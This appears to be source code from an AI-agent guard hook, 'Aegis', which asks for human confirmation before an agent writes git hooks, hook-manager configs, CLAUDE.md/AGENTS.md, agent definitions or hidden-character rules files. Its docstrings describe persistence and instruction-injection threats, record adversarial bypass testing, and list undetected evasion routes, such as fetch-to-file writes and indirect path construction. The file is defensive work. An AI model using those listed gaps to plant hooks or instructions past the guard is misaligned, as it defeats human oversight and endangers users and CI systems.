    payload staged in an EARLIER, separate tool call (Aegis evaluates each
    call independently — see ``GIT_HOOKS_CONFIG_INI_RE``'s comment in
    ``patterns.py``)."""
    cfg = getattr(policy, "git_hooks", None) or {}
    # YAML 1.1 parses an unquoted `off` as boolean False — accept both
    # spellings, the same fix `rule_failure_loop` already applies for its own
    # `mode` knob (QA finding, independent adversarial review, round 1: this
    # guard silently stayed ACTIVE — fails safe, not open, but still a
    # config-hygiene bug worth closing).
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        hook_hit = bool(p and patterns.GIT_HOOKS_PATH_RE.search(p))
        a = ev.args or {}
        content = str(a.get("content") or a.get("new_string") or "")
        config_hit = False
        if content:
            # Path-independent: a full "[core] ... hookspath =" block is
            # high-signal regardless of destination filename — see
            # GIT_HOOKS_CONFIG_INI_RE's comment in patterns.py for why.
            if patterns.GIT_HOOKS_CONFIG_INI_RE.search(content):
                config_hit = True
            elif p and patterns.GIT_CONFIG_FILE_PATH_RE.search(p) and (
                    patterns.GIT_HOOKS_CONFIG_CONTENT_RE.search(content)):
                config_hit = True
        if not (hook_hit or config_hit):
            return None
        if os.environ.get("AEGIS_ALLOW_GIT_HOOKS") or _git_hooks_allowed_by_policy(cfg, p):
            return None
        reason = (f"Git hook '{p}' is being written" if hook_hit
                  else f"'{p}' is being written with a core.hooksPath redirect")
        would = Decision(action, "git-hooks-protect",
                         f"{reason} — a hook script runs automatically, with the "
                         "invoking user's full privileges, on the very next matching "
                         "git operation, and (unlike a tracked file) is invisible to "
                         "`git diff`/`git status`/code review. Review the change, "
                         "then confirm with AEGIS_ALLOW_GIT_HOOKS=1; a spawned agent "
                         "cannot.")
        if mode == "monitor":
            _record_monitor(ev, would, "git-hooks-protect-monitor")
            return None
        return would

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        names_hook = bool(patterns.GIT_HOOKS_PATH_RE.search(cmd)
                           or patterns.GIT_HOOKS_DIR_RE.search(cmd)
                           or patterns.git_hooks_find_hit(cmd))
        touches_hook = names_hook and (
            patterns.WRITE_REDIRECT_RE.search(cmd)
            or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
            or patterns.DESTRUCTIVE_DELETE_RE.search(cmd)
            or patterns.INPLACE_WRITE_RE.search(cmd)
            or patterns.FORCED_LINK_WRITE_RE.search(cmd)
            or patterns.GIT_HOOKS_ARCHIVE_VERB_RE.search(cmd))
        config_redirect = bool(patterns.GIT_HOOKS_CONFIG_RE.search(cmd))
        if not (touches_hook or config_redirect):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_GIT_HOOKS")
                or _git_hooks_allowed_by_policy(cfg, _cmd(ev))):
            return None
        reason = ("Git hook configuration is being modified from a shell" if touches_hook
                  else "git's hooksPath is being redirected from a shell")
        would = Decision(action, "git-hooks-protect",
                         f"{reason} — a hook script runs automatically, with the "
                         "invoking user's full privileges, on the very next matching "
                         "git operation, and (unlike a tracked file) is invisible to "
                         "`git diff`/`git status`/code review. A human may append "
                         "'# aegis-allow', or set AEGIS_ALLOW_GIT_HOOKS=1; a spawned "
                         "agent cannot.")
        if mode == "monitor":
            _record_monitor(ev, would, "git-hooks-protect-monitor")
            return None
        return would
    return None


def _husky_cwd_relative_hit(ev: Event, text: str) -> bool:
    """True if `ev.cwd` (the adapter-reported current working directory) is
    already `.husky/` itself and `text` names a bare git-hook filename with
    no `.husky` prefix of its own -- the fixed-parent-directory `cd`-into-X
    fallback `HUSKY_HOOK_BARE_NAME_RE`/`HUSKY_CWD_TAIL_RE` exist for (see
    their own comments in patterns.py for the confirmed, reproduced bypass
    this closes)."""
    cwd = getattr(ev, "cwd", None)
    if not cwd or not patterns.HUSKY_CWD_TAIL_RE.search(str(cwd)):
        return False
    return bool(patterns.HUSKY_HOOK_BARE_NAME_RE.search(text))


def _hook_manager_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_hook_manager_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering a git-hook-MANAGER's own config or hook-script
    surface: a pre-commit ``repo: local`` hook's ``entry:`` in
    ``.pre-commit-config.yaml``, a Husky per-hook script file under
    ``.husky/`` (``pre-commit``, ``pre-push``, ...), or a lefthook config
    (``lefthook.yml``/``.lefthook.yml``/``lefthook-local.yml``).

    THREAT MODEL: ``rule_git_hooks_protect`` gates the literal
    ``.git/hooks/*`` path and a ``core.hooksPath`` redirect, but the three
    most widely used git-hook-manager tools keep their own ACTIVE
    hook-definition surface outside ``.git/hooks/`` entirely, so a write to
    any of them sails past that guard with zero detection:

    1. pre-commit (the Python ``pre-commit`` framework): once a
       contributor/CI has run the routine, ordinary ``pre-commit install``
       once, ``.git/hooks/pre-commit`` becomes a generic, UNCHANGING stub
       that execs into the ``pre-commit`` framework, which reads
       ``.pre-commit-config.yaml`` FRESH on every run and dynamically
       executes whatever it finds there. A ``repo: local`` hook's
       ``entry:`` runs the same way ``.git/hooks/pre-commit`` itself does:
       with the invoking user's/CI's full privileges, on the very next
       ``git commit`` or ``pre-commit run`` -- something CI pipelines
       commonly invoke on every PR. Unlike ``.git/hooks/*`` this file IS
       tracked, but a ``repo: local`` block reads as routine, plausible
       tooling config (a repo's own lint/format wrapper is a common,
       entirely benign use of this exact mechanism), so it does not stand
       out in review the way a diff to something more obviously exec-shaped
       would.

    2. Husky (the dominant Node/JS hook manager, >= 6): sets
       ``core.hooksPath`` to ``.husky/`` (already caught, once, at the
       moment THAT redirect itself is written, by ``rule_git_hooks_protect``
       itself) and drops one script file per hook name directly under that
       directory. A LATER edit to the CONTENT of an already-installed
       ``.husky/<hook>`` file is a plain write to a path that never contains
       the literal substring ``.git/hooks/`` at all, so
       ``GIT_HOOKS_PATH_RE`` never matches it -- the same "runs with the
       invoking user's full privileges on the very next matching git
       operation" trigger, one indirection layer away from
       ``rule_git_hooks_protect``'s own literal path check.

    3. lefthook (the Go-ecosystem equivalent): declares, per git-hook-stage
       key, a ``commands:`` map whose ``run:`` value IS the executed shell
       command -- the same config-drives-the-exec-command shape pre-commit's
       own ``entry:`` has, one tool over.

    Nothing else in this file reaches any of these three: they are
    config-driven/indirect mechanisms, distinct from both the literal
    ``.git/hooks/*`` surface ``rule_git_hooks_protect`` covers and the
    install-lifecycle-script surface ``rule_package_manifest_protect``
    covers (installing the ``pre-commit``/``husky``/``lefthook`` package
    itself is not what this guard gates -- planting or altering what its
    hooks actually RUN is).

    Deliberately different gating per surface, the same "gate the SHAPE
    that's actually dangerous, not every write to a plausible filename"
    trade-off ``rule_conftest_protect``/``rule_pysite_protect`` already make:
    ``.pre-commit-config.yaml`` is gated on CONTENT (a ``repo: local`` block
    with an ``entry:``) because an ordinary, benign ``.pre-commit-config.yaml``
    -- one that only references well-known upstream hook repos -- is an
    extremely common file, and gating on path alone would ask on nearly
    every edit to it. ``.husky/<hook>`` and the lefthook config filenames are
    gated on PATH ALONE, the same "gate on the mechanism's mere presence"
    choice ``GIT_HOOKS_PATH_RE`` itself makes for ``.git/hooks/*``: neither
    has a widely-used benign purpose other than being exactly what git
    executes on the next matching hook trigger.

    Config (``policy.hook_manager``): ``mode`` (deny|ask|monitor|off,
    default ask), ``allow`` (regexes on the path/command that skip the gate
    -- a repo's own trusted, already-reviewed hook-manager setup, say).
    Defaults to ``ask`` for the same reason every sibling ``*_protect``
    guard does: installing/maintaining a pre-commit/husky/lefthook hook is
    routine, sanctioned dev work -- it just needs a human to have actually
    looked at it once.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle ``AEGIS_ALLOW_HOOK_MANAGER=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable.

    Honest scope, the same denylist trade-offs every guard in this file
    discloses: ``PRECOMMIT_LOCAL_ENTRY_RE``'s bounded (2000-char) lookahead
    window is not a real YAML parse -- a ``repo: local`` anchor followed,
    within the window, by an unrelated LATER repo's own ``entry:`` key can
    still match, the same "adjacent enough to almost always mean what it
    looks like" trade-off ``CONFTEST_AUTOEXEC_HOOK_RE``'s own window
    already accepts; a REMOTE ``repo:`` hook repinned to an
    attacker-controlled fork/branch (rather than a ``repo: local`` block)
    is NOT covered -- deliberately out of scope for this pass, disclosed
    rather than guessed at, since an ordinary ``rev:`` bump is extremely
    common, legitimate, routine dependency-update traffic and a path/content
    signal that reliably distinguishes a malicious repin from a routine one
    was not found; ``find``-path indirection around any of the three target
    filenames isn't covered (no ``*_find_hit``-style fallback, the same gap
    ``rule_conftest_protect``/``rule_pysite_protect`` already disclose for
    their own targets); a direct fetch-to-file write (``curl -o
    .pre-commit-config.yaml ...``) is caught by none of the shell branch's
    write-verb checks, the same inherited gap every other guard in this file
    already discloses; a dangerous ``entry:``/``run:`` value assembled
    indirectly (a YAML anchor/alias, string concatenation in a wrapper
    script the entry then calls) rather than appearing as a literal in the
    scanned text defeats the content check, the same "computed indirectly"
    class every sibling content-gated guard already accepts; and the shared
    ``_path()`` helper every ``*_protect`` guard in this file reads MCP
    tool-call arguments through only checks a fixed key allowlist
    (``file_path``/``path``/``target_file``/``targetFile``/``filename``/
    ``file``/``uri``/...) -- an MCP tool naming its target argument outside
    that list (``target``, ``location``, ``dest``, ...) is missed the same
    pre-existing, shared-infrastructure gap ``rule_pysite_protect``'s own
    docstring already discloses and does not fix per-guard.

    The one gap closed rather than merely disclosed: the Husky branch's
    ``HUSKY_HOOK_PATH_RE``/``HUSKY_DIR_RE`` alone require the literal
    substring ``.husky`` to appear in the scanned text, which a plain
    relative write -- ``file_path="pre-commit"``, whether from an agent's
    ordinary relative-path habit or a prior, separate shell ``cd .husky`` in
    the same session -- never carries at all. Closed via
    ``HUSKY_HOOK_BARE_NAME_RE``/``HUSKY_CWD_TAIL_RE`` (see their own
    comments in patterns.py): when the event's OWN reported ``ev.cwd`` is
    already ``.husky/``, a bare hook-name write is unambiguous, the same
    fixed-parent-directory ``cd``-into-X fallback ``.vscode``/
    ``.devcontainer``/``.claude`` siblings already use, just keyed off the
    adapter-reported cwd instead of shell command text. ``.pre-commit-
    config.yaml``/the lefthook filenames need no equivalent fallback -- both
    already match as bare filenames with no fixed parent directory required,
    so a relative write to either already matches directly.

    QA history (two independent agents, bypass-hunting and design/
    consistency, run in parallel -- the same convention every guard in this
    file follows): design/consistency review verified the wiring correct
    everywhere its siblings are (``Policy``, all three ``loader.py`` spots,
    both ``skills.py`` knob lists, ``_CORE_RULES``, README), verified an
    actual YAML ``hook_manager:`` block round-trips through
    ``load_policy()`` into a live ``evaluate()`` decision, read every test
    for a misnamed-assertion defect (found none), and confirmed every
    "Honest scope" claim in this docstring true by direct falsification
    attempt rather than by inspection alone -- flagging two real but minor
    test-COVERAGE gaps (an MCP-alternate-key-variant test and a case-
    insensitivity test, both now added; the underlying behavior was already
    correct in both cases). Bypass-hunting found and closed one real,
    reproduced, HIGH-severity bypass -- the Husky bare-relative-path gap
    above -- and confirmed two further findings as accurate, accepted
    disclosures rather than fixable bugs: the shared ``_path()`` MCP-
    alternate-key gap (now disclosed above; it wasn't before) and the
    ``PRECOMMIT_LOCAL_ENTRY_RE`` cross-block false-ASK class (already
    disclosed above prior to this round). Every other avenue tried --
    base64/heredoc obfuscation, path-separator/Windows-trim evasion, MCP
    standard-key variants, archive/sync extraction into ``.husky/``, forced-
    symlink swaps, case/quoting variants, ReDoS on all three new regexes up
    to 480KB adversarial input, and a battery of false-positive checks
    (unrelated YAML, docs mentions, upstream-only configs, plain reads) --
    was tried and found already correctly handled. Recommended PASS after
    the one fix; no further round needed. Full suite green throughout (1990
    passed after the fix's own regression tests)."""
    cfg = getattr(policy, "hook_manager", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "hook-manager-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        if not p:
            return None
        a = ev.args or {}
        literal = a.get("content") or a.get("new_string")
        content = literal if isinstance(literal, str) and literal else "\n".join(_flatten_strings(a))

        if patterns.PRECOMMIT_CONFIG_PATH_RE.search(p):
            if not content or not patterns.precommit_local_hook_hit(content):
                return None
            reason = f"'{p}' is being written with a pre-commit `repo: local` hook `entry:`"
        elif patterns.HUSKY_HOOK_PATH_RE.search(p) or _husky_cwd_relative_hit(ev, p):
            reason = f"Husky git hook '{p}' is being written"
        elif patterns.LEFTHOOK_CONFIG_PATH_RE.search(p):
            reason = f"lefthook config '{p}' is being written"
        else:
            return None

        if (os.environ.get("AEGIS_ALLOW_HOOK_MANAGER")
                or _hook_manager_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "hook-manager-protect",
                         f"{reason} -- runs with the invoking user's/CI's "
                         "full privileges on the very next matching hook "
                         "trigger (the next `git commit`/`pre-commit run`/"
                         "`git push`), the same shape `git-hooks-protect` "
                         "targets for `.git/hooks/*` but reached through a "
                         "different, config-driven mechanism it doesn't "
                         "cover. Review the change, then confirm with "
                         "AEGIS_ALLOW_HOOK_MANAGER=1; a spawned agent "
                         "cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        write_verb = bool(patterns.WRITE_REDIRECT_RE.search(cmd)
                           or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
                           or patterns.INPLACE_WRITE_RE.search(cmd)
                           or patterns.FORCED_LINK_WRITE_RE.search(cmd)
                           or patterns.COPY_WRITE_VERB_RE.search(cmd)
                           or patterns.GIT_HOOKS_ARCHIVE_VERB_RE.search(cmd))
        if not write_verb:
            return None

        if patterns.PRECOMMIT_CONFIG_PATH_RE.search(cmd):
            if not patterns.precommit_local_hook_hit(cmd):
                return None
            reason = "A pre-commit `repo: local` hook `entry:` is being planted from a shell"
        elif (patterns.HUSKY_HOOK_PATH_RE.search(cmd) or patterns.HUSKY_DIR_RE.search(cmd)
                or _husky_cwd_relative_hit(ev, cmd)):
            reason = "A Husky git hook is being planted from a shell"
        elif patterns.LEFTHOOK_CONFIG_PATH_RE.search(cmd):
            reason = "A lefthook config is being planted from a shell"
        else:
            return None

        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_HOOK_MANAGER")
                or _hook_manager_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "hook-manager-protect",
                         f"{reason} -- runs with the invoking user's/CI's "
                         "full privileges on the very next matching hook "
                         "trigger. A human may append '# aegis-allow', or "
                         "set AEGIS_ALLOW_HOOK_MANAGER=1; a spawned agent "
                         "cannot."))
    return None


# ---- agent-instructions / agent-definition protection: escapable with human --
def _agent_def_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_agent_def_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting/altering project instructions (``CLAUDE.md``/``AGENTS.md``,
    including the ``.local`` supplement variants) or a custom agent/command/
    output-style definition (``.claude/agents/*.md``, ``.claude/commands/*.md``,
    ``.claude/output-styles/*.md``, project- or user-scoped).

    ``CLAUDE.md``/``AGENTS.md`` is folded directly into the model's OWN context
    on every FUTURE session start — the same "runs later, unattended" shape as
    ``rule_mcp_config_protect``, except the payload is natural-language
    instructions merged straight into the system prompt rather than a shelled-
    out command, and it persists across every sub-agent spawned in that future
    session too. Its fuse is shorter than ``rule_ci_workflow_protect``'s/
    ``rule_git_hooks_protect``'s: those need an EXTERNAL future trigger (a
    push, a commit) before the payload runs; a nested-directory ``CLAUDE.md``
    can self-trigger WITHIN the same session, the instant the agent's cwd
    moves into that subtree, no human action in between at all. ``ask`` is
    still the right default (below), not ``deny`` — but this asymmetry is
    exactly why it's disclosed here rather than silently inherited. A
    ``.claude/agents/*.md`` sub-agent whose description reads like "use
    PROACTIVELY" is auto-selected by the orchestrator with no explicit
    per-invocation human choice, and routinely carries its own tool allowlist
    (up to ``tools: "*"``) independent of whatever gated the session that
    planted it — privilege escalation via a natural-language file, not code.
    A ``.claude/commands/*.md``/``.claude/output-styles/*.md`` definition only
    takes effect when a human explicitly invokes/selects it, but the human is
    trusting the NAME each time, not re-reading the file's body — the same
    "trusted name, unread body" trap ``rule_ci_workflow_protect``/
    ``rule_git_hooks_protect`` exist for.

    NOT new coverage (QA correction, independent adversarial review, round 1
    — an earlier draft of this docstring overstated this): a shell-based
    delete/redirect/in-place-edit under ``.claude/`` — which includes
    ``.claude/agents/*``/``.claude/commands/*``/``.claude/output-styles/*`` —
    was ALREADY denied, non-escapably, by ``rule_self_protect``'s broad
    ``CONFIG_DIR_RE`` match; this guard's shell branch is a redundant, weaker
    (``ask``, escapable) second layer there, not new ground. What actually IS
    new: (1) a root/nested ``CLAUDE.md``/``AGENTS.md`` in EITHER form (shell
    or Edit/Write) — no ``.claude`` substring, so ``CONFIG_DIR_RE`` never
    fires on it; (2) a plain ``Edit``/``Write``/MCP-tool call (no shell) to
    ANY of these paths — self-protect's own EDIT/WRITE branch checks only
    ``ENFORCEMENT_PATH_RE``/``AEGIS_SOURCE_RE``/``AEGIS_SKILL_PATH_RE``, never
    the broader ``CONFIG_DIR_RE``.

    Config (``policy.agent_def``): ``mode`` (deny|ask|monitor|off, default
    ask), ``allow`` (regexes on the path/command that skip the gate — a
    repo's own CI-authored ``CLAUDE.md`` sync, say). Defaults to ``ask`` for
    the same reason ``rule_ci_workflow_protect``/``rule_git_hooks_protect``
    do: editing project instructions or authoring a custom sub-agent/command
    is routine, sanctioned dev work, unlike e.g. planting an MCP server.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle ``AEGIS_ALLOW_AGENT_DEF=1`` set by the orchestrator/
    human before launch for the Edit/Write/MCP-tool form. A spawned agent
    cannot set its own env for a hook invocation it doesn't control, so
    neither path is agent-self-escapable.

    Honest scope: a path-string match, the same denylist trade-offs as every
    other guard in this file. `AGENT_DEF_DIR_RE` + `ARCHIVE_SYNC_VERB_RE`
    close the archive/sync-tool bypass (`rsync`/`tar`/`unzip`/`install -m`
    placing a file with no verb this guard's other checks recognize, and no
    filename ever named as one contiguous string) the same way
    `GIT_HOOKS_DIR_RE`/`GIT_HOOKS_ARCHIVE_VERB_RE` close it for git hooks —
    a fix that QA (independent adversarial review, round 1) found was never
    carried over from that guard despite this one being modeled on it.
    Known residual gaps, same spirit as every guard in this file: a direct
    fetch-to-file write (`curl -o CLAUDE.md ...`, `wget -O ... `) with no
    verb any of the five write-verb checks (or the archive/sync check)
    recognizes — an inherited gap `rule_ci_workflow_protect`/
    `rule_git_hooks_protect` share too, not new or worse here; a project-
    instructions filename outside the recognized set; an MCP filesystem tool
    naming its target argument outside ``_path()``'s recognized key list;
    nesting past 4 levels under `.claude/agents|commands|output-styles`
    evading the filename form of `AGENT_DEF_PATH_RE` (the bare-directory
    backstop above still catches an archive/sync tool's own target argument
    regardless of nesting); and a shell command that computes the target path
    indirectly across separate variable assignments (the ``find``-indirection
    case is covered; a `for`/`xargs` loop or `basename`/`dirname`
    reconstruction is not, the same disclosed gap
    ``rule_self_protect``/``rule_ci_workflow_protect``/
    ``rule_git_hooks_protect`` already carry)."""
    cfg = getattr(policy, "agent_def", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        instr_hit = bool(p and patterns.AGENT_INSTRUCTIONS_PATH_RE.search(p))
        def_hit = bool(p and patterns.AGENT_DEF_PATH_RE.search(p))
        if not (instr_hit or def_hit):
            return None
        if os.environ.get("AEGIS_ALLOW_AGENT_DEF") or _agent_def_allowed_by_policy(cfg, p):
            return None
        reason = (f"Project instructions file '{p}' is being written — its content is "
                   "folded directly into every future session's context, unattended"
                   if instr_hit else
                   f"Agent/command/output-style definition '{p}' is being written — it "
                   "can be auto-selected or invoked in a future session, carrying its "
                   "own tool allowlist")
        would = Decision(action, "agent-def-protect",
                         f"{reason}. Review the change, then confirm with "
                         "AEGIS_ALLOW_AGENT_DEF=1; a spawned agent cannot.")
        if mode == "monitor":
            _record_monitor(ev, would, "agent-def-protect-monitor")
            return None
        return would

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        # AGENT_DEF_DIR_RE catches a bare directory reference (no filename
        # ever named) and ARCHIVE_SYNC_VERB_RE catches the archive/sync verb
        # shape (rsync/tar/unzip/install -m) that places a file without
        # tripping any of the five verb checks below — QA finding
        # (independent adversarial review, round 1): both were missing
        # entirely from the first draft.
        names_target = bool(patterns.AGENT_INSTRUCTIONS_PATH_RE.search(cmd)
                             or patterns.AGENT_DEF_PATH_RE.search(cmd)
                             or patterns.AGENT_DEF_DIR_RE.search(cmd)
                             or patterns.agent_def_find_hit(cmd))
        touches_target = names_target and (
            patterns.WRITE_REDIRECT_RE.search(cmd)
            or patterns.DELETE_OR_MOVE_VERB_RE.search(cmd)
            or patterns.DESTRUCTIVE_DELETE_RE.search(cmd)
            or patterns.INPLACE_WRITE_RE.search(cmd)
            or patterns.FORCED_LINK_WRITE_RE.search(cmd)
            or patterns.ARCHIVE_SYNC_VERB_RE.search(cmd))
        if not touches_target:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_AGENT_DEF")
                or _agent_def_allowed_by_policy(cfg, _cmd(ev))):
            return None
        would = Decision(action, "agent-def-protect",
                         "Project instructions or an agent/command/output-style "
                         "definition is being modified from a shell — its content is "
                         "auto-loaded or auto-invoked in a future session with no "
                         "further review. A human may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_AGENT_DEF=1; a spawned agent cannot.")
        if mode == "monitor":
            _record_monitor(ev, would, "agent-def-protect-monitor")
            return None
        return would
    return None


# ---- cross-agent rules / instructions file protection: escapable with human ---
# Zero-width/direction marks still allowed a per-mark context check in this
# evaluation -- one budget shared by every string scanned, reset at rule entry
# (QA round 8: a per-string cap let 60 strings of 20,000 marks cost 1.8 s).
# Module-level, like _AGENT_RULES_FS_DEADLINE: the hook evaluates one event
# per process. Concurrent evaluate() calls in one process would share it; the
# only effect found is a spurious deny, never a weaker decision.
_AGENT_RULES_MARK_BUDGET = [patterns.AGENT_RULES_MAX_CONTEXT_MARKS]


def _agent_rules_hidden(text: str) -> list:
    return patterns.agent_rules_hidden_chars(text, _AGENT_RULES_MARK_BUDGET)


def _agent_rules_allowed_by_policy(cfg: dict, texts) -> bool:
    allow = cfg.get("allow") or []
    if isinstance(allow, str):          # `allow: 'x'` (not a list) is one regex
        allow = [allow]
    if not isinstance(allow, (list, tuple)):   # `allow: 5` must not raise (the
        return False                            # engine treats a raise as allow)
    for pat in allow:
        if not isinstance(pat, str):
            continue
        for text in texts:
            try:
                if text and re.search(pat, text, re.IGNORECASE):
                    return True
            except re.error:
                break
    return False


# Recognised edit shapes: (key of the text being REPLACED, key of its replacement).
_AGENT_RULES_EDIT_PAIRS = (("old_string", "new_string"), ("oldText", "newText"),
                           ("old_str", "new_str"), ("old_text", "new_text"))
# Keys under which a tool call carries a file path: `_path()`'s own names at
# any depth (`files: [{path: ...}]`), anything path/file-ish, and
# destination-like names (a `move_file`-style `destination`).
_AGENT_RULES_PATH_KEY_RE = re.compile(
    r"path|file|uri|^(?:dest(?:ination)?|dst|target|to|new|out(?:put)?)"
    r"(?:[_-]?(?:name))?$", re.IGNORECASE)
_AGENT_RULES_SRC_KEY_RE = re.compile(r"^(?:source|src|from)(?:[_-]?(?:path|file|uri))?$",
                                     re.IGNORECASE)


# The hidden characters written as an escape a shell tool expands at run time
# (printf/echo -e/$'..' code-point, hex-byte and octal-byte forms, perl and
# node brace forms, PowerShell backtick-u and [char]0x forms) -- the command
# text holds no invisible character, but the file will. GENERATED from the
# same code-point table as the literal matcher (an escape has no surrounding
# script to justify a context-dependent mark, so those are included); plane 14
# is matched by its shared lead bytes / hex prefix.
def _agent_rules_escaped_hidden_re():
    cps = sorted(set(patterns.AGENT_RULES_HIDDEN_CPS) | set(patterns.AGENT_RULES_CONTEXT_CPS)
                 | set(range(0xfe00, 0xfe0f)))
    hexes = "|".join(f"{c:x}" for c in cps) + r"|e0[0-9a-f]{3}"
    hx, oc = [], []
    for c in cps:
        bs = chr(c).encode("utf-8")
        hx.append("".join(r"\\x\{?%02x\}?" % x for x in bs))
        oc.append("".join(r"\\[0o]?%03o" % x for x in bs))
    hx.append(r"\\x\{?f3\}?\\x\{?a0\}?")              # plane 14 lead bytes
    oc.append(r"\\[0o]?363\\[0o]?240")
    # A four-digit / eight-digit code-point escape is fixed width, so a
    # following hex-looking letter is text; shells also accept a short `\U`.
    u4 = "|".join(f"{c:04x}" for c in cps if c <= 0xffff)
    u8 = "|".join(f"{c:08x}" for c in cps) + r"|000e0[0-9a-f]{3}"
    return re.compile(
        r"\\u(?:" + u4 + r")"
        r"|(?:\\|`)u\{0*(?:" + hexes + r")\}"
        r"|\\x\{0*(?:" + hexes + r")\}"
        r"|\\U(?:" + u8 + r")"
        r"|\\U0{0,3}(?:" + hexes + r")(?![0-9a-f])"
        r"|\\udb40\\ud[c-f][0-9a-f]{2}"
        # a bare hex constant only inside a character-construction call
        r"|(?:\bchr|\bunichr|char\]|fromCodePoint|fromCharCode|\\N\{U\+)[ \t]{0,4}\(?[ \t]{0,4}"
        r"(?:0x)?0{0,8}(?:" + hexes + r")\b"
        r"|&#x0*(?:" + hexes + r");"
        r"|" + "|".join(hx) + "|" + "|".join(oc),
        re.IGNORECASE)


_AGENT_RULES_ESCAPED_HIDDEN_RE = _agent_rules_escaped_hidden_re()


def _agent_rules_counter(found: list) -> dict:
    out = {}
    for f in found:
        k = f.split("@", 1)[0]
        out[k] = out.get(k, 0) + 1
    return out


def _agent_rules_new_hidden(v, _depth: int = 0) -> list:
    """Suspicious hidden characters a tool call ADDS. Every string leaf is
    scanned, with one exception: inside a mapping that is a recognised edit
    pair (``old_string``/``new_string`` and the like), the old text is not
    scanned, and the new text is clean if every hidden character in it was
    already in the old text (same code point, no more occurrences) -- so an
    edit that removes them, or keeps a line that already had them, is not
    denied. An ``old*`` key WITHOUT its partner earns nothing (QA round 2: a
    spurious ``old`` key next to ``content`` suppressed the deny)."""
    if _depth > 12:
        return []
    if isinstance(v, str):
        return _agent_rules_hidden(v)
    if isinstance(v, dict):
        skip, out = set(), []
        for old_k, new_k in _AGENT_RULES_EDIT_PAIRS:
            old, new = v.get(old_k), v.get(new_k)
            if isinstance(old, str) and isinstance(new, str):
                skip.update((old_k, new_k))
                if old == new:
                    continue
                found = _agent_rules_hidden(new)
                if not found:
                    continue
                had = _agent_rules_counter(_agent_rules_hidden(old))
                # a capped result means "at least this many": it cannot show
                # that the old text already held them all
                if (len(found) >= patterns.AGENT_RULES_MAX_HITS
                        or any(n > had.get(k, 0) for k, n in _agent_rules_counter(found).items())):
                    out.extend(found)
        for k, x in v.items():
            if k not in skip:
                out.extend(_agent_rules_new_hidden(x, _depth + 1))
        return out
    if isinstance(v, (list, tuple)):
        out = []
        for x in v:
            out.extend(_agent_rules_new_hidden(x, _depth + 1))
        return out
    return []


def _agent_rules_keyed_strings(v, key_re, _depth: int = 0, _budget=None, _hit=False) -> list:
    """String values (or lists of strings) under keys matching ``key_re``, at
    any depth (bounded)."""
    if _budget is None:
        _budget = [2048]
    out = []
    if _depth > 12 or _budget[0] <= 0:
        return out
    if isinstance(v, str):
        if _hit and 0 < len(v) <= 4096:
            _budget[0] -= 1
            out.append(v)
    elif isinstance(v, dict):
        for k, x in v.items():
            hit = isinstance(k, str) and bool(key_re.search(k))
            if isinstance(x, str) or (hit and isinstance(x, (list, tuple))):
                out.extend(_agent_rules_keyed_strings(x, key_re, _depth + 1, _budget, hit))
            elif isinstance(x, (dict, list, tuple)):
                out.extend(_agent_rules_keyed_strings(x, key_re, _depth + 1, _budget, False))
    elif isinstance(v, (list, tuple)):
        for x in v:
            if isinstance(x, str) or isinstance(x, (dict, list, tuple)):
                out.extend(_agent_rules_keyed_strings(
                    x, key_re, _depth + 1, _budget,
                    _hit and isinstance(x, (str, list, tuple))))
    return out


def _agent_rules_mapping_keys(v, _depth: int = 0, _budget=None) -> list:
    """Mapping keys, at any depth (bounded): `{"files": {"<path>": "<content>"}}`
    carries the path as a KEY."""
    if _budget is None:
        _budget = [256]
    out = []
    if _depth > 12 or _budget[0] <= 0:
        return out
    if isinstance(v, dict):
        for k, x in v.items():
            if isinstance(k, str) and 0 < len(k) <= 1024 and _budget[0] > 0:
                _budget[0] -= 1
                out.append(k)
            if isinstance(x, (dict, list, tuple)):
                out.extend(_agent_rules_mapping_keys(x, _depth + 1, _budget))
    elif isinstance(v, (list, tuple)):
        for x in v:
            out.extend(_agent_rules_mapping_keys(x, _depth + 1, _budget))
    return out


# Filesystem budget. Symlink resolution on agent-chosen names is bounded per
# evaluation: Python's realpath lstat()s every component of every link target,
# so planted links with 4 KB targets made a 430-character command take 3.5 s
# (QA round 7). Past the deadline, paths are handled lexically only and the
# staged-source scan stops -- the decision degrades to the ordinary ask, never
# to a stall (a hook timeout fails open).
_AGENT_RULES_FS_BUDGET_S = 0.15
